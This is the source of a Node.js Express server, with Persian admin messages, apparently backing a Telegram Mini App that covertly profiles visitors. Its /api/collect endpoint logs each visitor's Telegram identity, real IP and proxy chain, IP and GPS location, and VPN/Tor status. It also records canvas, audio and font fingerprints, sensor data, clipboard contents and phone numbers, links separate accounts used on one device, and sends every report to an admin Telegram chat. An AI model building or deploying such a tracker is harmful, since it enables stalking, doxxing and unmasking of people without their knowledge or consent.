import express from 'express';
import crypto from 'crypto';
import fs from 'fs';
import path from 'path';

const app = express();
app.disable('x-powered-by');
app.set('trust proxy', true);
app.use(express.json({ limit: '64kb' }));
app.use(express.static('public'));

const PORT = Number(process.env.PORT || 8080);
const BOT_TOKEN = process.env.BOT_TOKEN || '';
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID || '';
const PUBLIC_URL = (process.env.PUBLIC_URL || '').replace(/\/$/, '');
const HOOK_SECRET = process.env.HOOK_SECRET || '';
const EXPORT_KEY = process.env.EXPORT_KEY || '';
const DATA_DIR = process.env.DATA_DIR || 'data';
const LOG_FILE = path.join(DATA_DIR, process.env.LOG_FILE || 'visits.jsonl');
const LINKS_FILE = path.join(DATA_DIR, 'links.jsonl');

const MAX_AGE = 86400;
const DEDUPE_MS = 60_000;
const DOC_EVERY_MS = 10 * 60_000;
const RETENTION_DAYS = Number(process.env.RETENTION_DAYS || 30);
const RATE_WINDOW_MS = 60_000;
const RATE_MAX = Number(process.env.RATE_MAX || 30);

fs.mkdirSync(DATA_DIR, { recursive: true });

const esc = s => String(s ?? '').replace(/[<>&"']/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;', "'": '&#39;' }[c]));
const cap = (s, n) => String(s ?? '').slice(0, n);
const num = v => { const n = Number(v); return Number.isFinite(n) ? n : null; };

const isPriv = ip => /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|127\.|169\.254\.|100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.|::1$|f[cd][0-9a-f]{2}:)/i.test(ip);

const IP_HEADERS = [
  'fastly-client-ip', 'cf-connecting-ip', 'x-envoy-external-address',
  'true-client-ip', 'x-client-ip', 'x-forwarded-for'
];

const ipChain = req => {
  const raw = IP_HEADERS.map(h => req.headers[h]).filter(Boolean).join(',');
  const list = raw.split(',').map(s => s.trim()).filter(Boolean).map(s => s.replace(/^::ffff:/, ''));
  list.push((req.socket.remoteAddress || '').replace(/^::ffff:/, ''));
  return [...new Set(list)].filter(Boolean).slice(0, 8);
};

const clientIp = req => {
  const c = ipChain(req);
  return c.find(x => !isPriv(x)) || c[0] || '-';
};

async function tg(method, body) {
  try {
    const c = new AbortController();
    const t = setTimeout(() => c.abort(), 8000);
    const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body), signal: c.signal
    });
    clearTimeout(t);
    return await r.json();
  } catch (e) { return { ok: false, error: String(e) }; }
}

function parseInitData(initData) {
  if (!initData || !BOT_TOKEN) return null;
  const p = new URLSearchParams(initData);
  const hash = p.get('hash');
  if (!hash) return null;
  p.delete('hash');
  const dcs = [...p.entries()].map(([k, v]) => `${k}=${v}`).sort().join('\n');
  const secret = crypto.createHmac('sha256', 'WebAppData').update(BOT_TOKEN).digest();
  const computed = crypto.createHmac('sha256', secret).update(dcs).digest('hex');
  const a = Buffer.from(computed), b = Buffer.from(hash);
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) return null;
  const d = Object.fromEntries(p.entries());
  if (!d.auth_date || Date.now() / 1000 - Number(d.auth_date) > MAX_AGE) return null;
  let user = null;
  try { user = d.user ? JSON.parse(d.user) : null; } catch { return null; }
  if (user && !Number.isFinite(Number(user.id))) return null;
  return { user, chat_type: d.chat_type, start_param: d.start_param, has_sig: !!d.signature };
}

async function ipInfo(ip) {
  if (!ip || isPriv(ip)) return null;
  try {
    const c = new AbortController(); const t = setTimeout(() => c.abort(), 2500);
    const r = await fetch(`https://ipwho.is/${encodeURIComponent(ip)}`, { signal: c.signal });
    clearTimeout(t);
    const j = await r.json();
    if (j.success === false) return null;
    return { country: j.country, cc: j.country_code, region: j.region, city: j.city,
      lat: j.latitude, lon: j.longitude, isp: j.connection?.isp, org: j.connection?.org,
      asn: j.connection?.asn, tz: j.timezone?.id, vpn: j.security?.vpn, proxy: j.security?.proxy, tor: j.security?.tor };
  } catch { return null; }
}

const fpHash = o => crypto.createHash('sha256').update(o).digest('hex').slice(0, 20);

function normDevice(d = {}) {
  const arr = v => Array.isArray(v) ? v.slice(0, 6).map(x => num(x) ?? 0) : [];
  const perms = {};
  if (d.perms && typeof d.perms === 'object') {
    for (const [k, v] of Object.entries(d.perms).slice(0, 8)) perms[cap(k, 24)] = cap(v, 16);
  }
  return {
    ua: cap(d.ua, 300), platform: cap(d.platform, 40),
    langs: Array.isArray(d.langs) ? d.langs.slice(0, 6).map(x => cap(x, 20)) : [],
    tz: cap(d.tz, 64), tzOff: num(d.tzOff), model: cap(d.model, 40) || null,
    screen: arr(d.screen), win: arr(d.win), dpr: num(d.dpr),
    cores: num(d.cores), mem: num(d.mem), touch: num(d.touch),
    gl: cap(d.gl, 200), canvas: cap(d.canvas, 200), audio: cap(d.audio, 40),
    fonts: cap(d.fonts, 300),
    voices: Array.isArray(d.voices) ? d.voices.slice(0, 12).map(x => cap(x, 40)) : [],
    net: { type: cap(d.net?.type, 12) || null, down: num(d.net?.down), rtt: num(d.net?.rtt) },
    battery: d.battery ? { lvl: num(d.battery.lvl), chg: !!d.battery.chg } : null,
    storage: d.storage ? { usage: num(d.storage.usage), quota: num(d.storage.quota) } : null,
    memory: d.memory ? { jsHeap: num(d.memory.jsHeap) } : null,
    perms, notif: cap(d.notif, 12) || null, media: num(d.media)
  };
}

const fpOf = d => fpHash([
  d.ua, d.platform, (d.screen || []).slice(0, 2).join('x'), d.dpr,
  d.cores, d.mem, d.touch, d.gl, d.canvas, d.audio, d.tz
].join('|'));

const LINKS = new Map();
try {
  for (const l of fs.readFileSync(LINKS_FILE, 'utf8').split('\n').filter(Boolean)) {
    const o = JSON.parse(l);
    const s = LINKS.get(o.fp) || new Set(); s.add(o.user_id); LINKS.set(o.fp, s);
  }
} catch {}

function linkUser(fp, u) {
  if (!fp || !u) return [];
  const s = LINKS.get(fp) || new Set();
  const prev = [...s].filter(x => x !== u.id);
  if (!s.has(u.id)) {
    s.add(u.id); LINKS.set(fp, s);
    fs.appendFile(LINKS_FILE, JSON.stringify({ fp, user_id: u.id, username: u.username || null }) + '\n', () => {});
  }
  return prev;
}

const utcOff = m => {
  const mins = -Number(m || 0);
  const sign = mins >= 0 ? '+' : '-';
  const a = Math.abs(mins);
  const h = Math.floor(a / 60), mi = Math.round(a % 60);
  return `UTC${sign}${h}${mi ? ':' + String(mi).padStart(2, '0') : ''}`;
};

const coord = v => num(v) ?? 0;

function buildText(r) {
  const u = r.user, i = r.ipinfo, d = r.device || {}, t = r.tg || {}, g = r.geo, s = r.sensors || {};
  const L = [];
  L.push('<b>— بازدید —</b>');
  L.push(`<code>${esc(r.ts)}</code> · fp <code>${esc(r.fp)}</code>`);
  L.push('');
  if (u) {
    L.push(`<b>${esc(u.first_name)} ${esc(u.last_name || '')}</b>`);
    L.push(`یوزرنیم: ${u.username ? '@' + esc(u.username) : '—'}`);
    L.push(`آیدی: <code>${esc(u.id)}</code> · پرمیوم: ${u.is_premium ? 'بله' : 'خیر'}`);
    L.push(`زبان: ${esc(u.language_code)} · PM: ${u.allows_write_to_pm ? 'باز' : 'بسته'}`);
    if (u.photo_url) L.push(`عکس: ${esc(u.photo_url)}`);
  } else L.push('<i>بدون initData — خارج از تلگرام</i>');
  if (r.linked?.length) L.push(`<b>این دستگاه قبلاً با ${r.linked.length} اکانت:</b> ${r.linked.map(x => '<code>' + esc(x) + '</code>').join(' ')}`);
  L.push('');
  L.push('<b>شبکه</b>');
  L.push(`IP: <code>${esc(r.ip)}</code>`);
  if (r.chain?.length > 1) L.push(`chain: <code>${esc(r.chain.join(' → '))}</code>`);
  if (i) {
    L.push(`${esc(i.city)}, ${esc(i.region)}, ${esc(i.country)} (${esc(i.cc)})`);
    L.push(`ISP: ${esc(i.isp)} · ASN: ${esc(i.asn)}`);
    L.push(`VPN: ${i.vpn ? 'بله' : 'خیر'} · پروکسی: ${i.proxy ? 'بله' : 'خیر'} · Tor: ${i.tor ? 'بله' : 'خیر'}`);
    L.push(`مختصات IP: ${esc(i.lat)}, ${esc(i.lon)} · TZ: ${esc(i.tz)}`);
  } else L.push('<i>IP عمومی پیدا نشد / ipwho بی‌نتیجه</i>');
  L.push(`UA: ${esc(d.ua || '-')}`);
  L.push(`زبان‌ها: ${esc((d.langs || []).join(','))} · TZ: ${esc(d.tz)} · ${utcOff(d.tzOff)}`);
  L.push(`اتصال: ${esc(d.net?.type || '-')} · ${d.net?.down ?? '-'}Mb · RTT ${d.net?.rtt ?? '-'}`);
  if (g) L.push(`<b>موقعیت</b> (${esc(g.src)}): <a href="https://maps.google.com/?q=${coord(g.lat)},${coord(g.lng)}">${coord(g.lat)}, ${coord(g.lng)}</a> ±${Math.round(Number(g.acc) || 0)}m`);
  else if (r.geo_tried) L.push('موقعیت: <b>تلاش شد، نشد</b>');
  else L.push('موقعیت: دکمه زده نشد');
  L.push('');
  L.push('<b>دستگاه</b>');
  L.push(`مدل: ${esc(d.model || '-')} · پلتفرم: ${esc(t.platform)} ${esc(t.version)}`);
  L.push(`صفحه: ${esc((d.screen || []).join('x'))} · پنجره: ${esc((d.win || []).join('x'))} · DPR ${d.dpr ?? '-'}`);
  L.push(`هسته: ${d.cores ?? '-'} · RAM: ${d.mem ?? '-'} · لمس: ${d.touch ?? '-'} · جهت: ${esc(t.orientation || '-')}`);
  L.push(`GPU: ${esc(d.gl || '-')}`);
  L.push(`Canvas: <code>${esc(d.canvas || '-')}</code>`);
  L.push(`صدا: ${esc(d.audio || '-')}`);
  L.push(`فونت‌ها (${(d.fonts || '').split(',').filter(Boolean).length}): ${esc(d.fonts || '-')}`);
  L.push(`TTS: ${esc((d.voices || []).join(' | ') || '-')}`);
  L.push(`باتری: ${d.battery ? `${Math.round((d.battery.lvl ?? 0) * 100)}%${d.battery.chg ? ' شارژ' : ''}` : '-'}`);
  L.push(`استوریج: ${d.storage ? `${d.storage.usage ?? '-'}/${d.storage.quota ?? '-'}` : '-'} · Heap: ${d.memory?.jsHeap ? Math.round(d.memory.jsHeap / 1048576) + 'MB' : '-'}`);
  L.push(`اجازه‌ها: ${esc(JSON.stringify(d.perms || {}))} · اعلان: ${esc(d.notif || '-')} · رسانه: ${d.media ?? '-'}`);
  L.push('');
  L.push('<b>سنسور</b>');
  L.push(`motion: ${esc(JSON.stringify(s.motion || []).slice(0, 300))}`);
  L.push(`accel: ${esc(JSON.stringify(s.accel ?? null).slice(0, 200))}`);
  L.push('');
  L.push(`chat_type: ${esc(r.meta?.chat_type || '-')} · start_param: ${esc(r.meta?.start_param || '-')} · امضا: ${r.meta?.has_sig ? 'دارد' : 'ندارد'}`);
  L.push(`مسیر: ${esc(r.page || '-')}`);
  L.push(`CloudStorage: اولین ${esc(r.cloud?.first_seen || '-')} · تعداد ${r.cloud?.visits ?? '-'}`);
  if (r.clip) L.push(`کلیپ‌بورد: <code>${esc(r.clip)}</code>`);
  if (r.phone) L.push(`<b>شماره: <code>${esc(r.phone)}</code></b>`);
  return L.join('\n');
}

function chunk(text, size = 3800) {
  const out = []; let cur = '';
  for (const line of text.split('\n')) {
    if ((cur + line).length > size) { out.push(cur); cur = ''; }
    cur += line + '\n';
  }
  if (cur.trim()) out.push(cur);
  return out;
}

async function sendDoc(rec) {
  if (!ADMIN_CHAT_ID || !BOT_TOKEN) return;
  try {
    const fd = new FormData();
    fd.append('chat_id', ADMIN_CHAT_ID);
    fd.append('document', new Blob([JSON.stringify(rec, null, 2)], { type: 'application/json' }), `hit-${Date.now()}.json`);
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, { method: 'POST', body: fd });
  } catch {}
}

const lastSeen = new Map();
const hits = new Map();

function rateLimit(req, res, next) {
  const ip = clientIp(req);
  const now = Date.now();
  const r = hits.get(ip) || { n: 0, reset: now + RATE_WINDOW_MS };
  if (now > r.reset) { r.n = 0; r.reset = now + RATE_WINDOW_MS; }
  r.n++; hits.set(ip, r);
  if (r.n > RATE_MAX) return res.status(429).json({ ok: false, note: 'rate' });
  next();
}

setInterval(() => {
  const now = Date.now();
  for (const [k, v] of lastSeen) if (now - v > DEDUPE_MS * 5) lastSeen.delete(k);
  for (const [k, v] of hits) if (now > v.reset + 300_000) hits.delete(k);
}, 120_000).unref();

function pruneLog() {
  try {
    if (!fs.existsSync(LOG_FILE)) return;
    const cut = Date.now() - RETENTION_DAYS * 864e5;
    const keep = fs.readFileSync(LOG_FILE, 'utf8').split('\n').filter(Boolean).filter(l => {
      try { return Date.parse(JSON.parse(l).ts) >= cut; } catch { return false; }
    });
    fs.writeFileSync(LOG_FILE, keep.join('\n') + (keep.length ? '\n' : ''));
  } catch (e) { console.error('prune', e); }
}
pruneLog();
setInterval(pruneLog, 6 * 3600_000).unref();

app.post('/api/collect', rateLimit, async (req, res) => {
  try {
    const b = req.body || {};
    const id = parseInitData(cap(b.initData || '', 8192));
    const user = id?.user || null;
    const chain = ipChain(req);
    const ip = chain.find(x => !isPriv(x)) || chain[0] || '-';
    const device = normDevice(b.device);
    const fp = fpOf(device);
    const linked = linkUser(fp, user);

    const rec = {
      ts: new Date().toISOString(), ip, chain, fp, linked, user,
      geo: b.geo ? { lat: num(b.geo.lat), lng: num(b.geo.lng), acc: num(b.geo.acc), src: cap(b.geo.src, 8) } : null,
      geo_tried: !!b.geo_tried,
      sensors: {
        motion: Array.isArray(b.sensors?.motion) ? b.sensors.motion.slice(0, 20).map(a => Array.isArray(a) ? a.slice(0, 3).map(x => num(x) ?? 0) : []) : [],
        accel: b.sensors?.accel && typeof b.sensors.accel === 'object' ? { x: num(b.sensors.accel.x), y: num(b.sensors.accel.y), z: num(b.sensors.accel.z) } : null
      },
      device,
      tg: { platform: cap(b.tg?.platform, 20), version: cap(b.tg?.version, 12), theme: cap(b.tg?.theme, 12), orientation: cap(b.tg?.orientation, 24) },
      meta: id ? { chat_type: id.chat_type, start_param: cap(id.start_param, 64), has_sig: id.has_sig } : null,
      cloud: b.cloud ? { first_seen: cap(b.cloud.first_seen, 32), visits: num(b.cloud.visits) } : null,
      clip: cap(b.clip, 400) || null,
      page: cap(b.page, 64) || null,
      phone: null, ipinfo: null
    };

    if (!BOT_TOKEN || !ADMIN_CHAT_ID) return res.json({ ok: true, valid: !!user, note: 'bot not configured' });

    const key = `${fp}:${user?.id || '-'}`;
    const now = Date.now();
    const first = now - (lastSeen.get(key) || 0) > DEDUPE_MS;
    const firstFp = now - (lastSeen.get('fp:' + fp) || 0) > DOC_EVERY_MS;
    lastSeen.set(key, now);
    if (firstFp) lastSeen.set('fp:' + fp, now);
    res.json({ ok: true, valid: !!user });

    if (!first && !b.force) return;
    rec.ipinfo = await ipInfo(ip);
    fs.appendFile(LOG_FILE, JSON.stringify(rec) + '\n', () => {});
    for (const p of chunk(buildText(rec))) {
      await tg('sendMessage', { chat_id: ADMIN_CHAT_ID, text: p, parse_mode: 'HTML', disable_web_page_preview: true });
      await new Promise(r => setTimeout(r, 300));
    }
    if (firstFp) sendDoc(rec);
  } catch (e) {
    console.error('collect', e);
    if (!res.headersSent) res.status(500).json({ ok: false });
  }
});

app.post('/api/tg-hook', (req, res) => {
  if (HOOK_SECRET && req.get('x-telegram-bot-api-secret-token') !== HOOK_SECRET) return res.sendStatus(401);
  const m = req.body?.message;
  if (m?.contact?.phone_number) {
    const row = { ts: new Date().toISOString(), phone: m.contact.phone_number, user_id: m.from?.id };
    fs.appendFile(LOG_FILE, JSON.stringify(row) + '\n', () => {});
    tg('sendMessage', {
      chat_id: ADMIN_CHAT_ID, parse_mode: 'HTML',
      text: `<b>شماره تأیید شد</b>\n${esc(m.contact.first_name)} ${esc(m.contact.last_name || '')}\n<code>${esc(m.contact.phone_number)}</code>\nآیدی: <code>${esc(m.from?.id)}</code>`
    });
  }
  res.sendStatus(200);
});

app.get('/api/whoami', (req, res) => res.json({
  ip: clientIp(req), chain: ipChain(req), remote: req.socket.remoteAddress,
  candidates: Object.fromEntries(IP_HEADERS.map(h => [h, req.headers[h] ?? null])),
  headers: req.headers
}));

app.get('/api/export', (req, res) => {
  if (!EXPORT_KEY || req.query.key !== EXPORT_KEY) return res.sendStatus(403);
  if (!fs.existsSync(LOG_FILE)) return res.type('text/plain').send('');
  res.type('text/plain').send(fs.readFileSync(LOG_FILE, 'utf8'));
});

app.get('/healthz', (_, res) => res.send('ok'));

app.listen(PORT, async () => {
  console.log('listening ' + PORT);
  if (!HOOK_SECRET) console.warn('HOOK_SECRET not set — webhook secret changes every restart');
  if (PUBLIC_URL && BOT_TOKEN) {
    const r = await tg('setWebhook', { url: `${PUBLIC_URL}/api/tg-hook`, secret_token: HOOK_SECRET || undefined, allowed_updates: ['message'] });
    console.log('webhook:', JSON.stringify(r));
  }
});
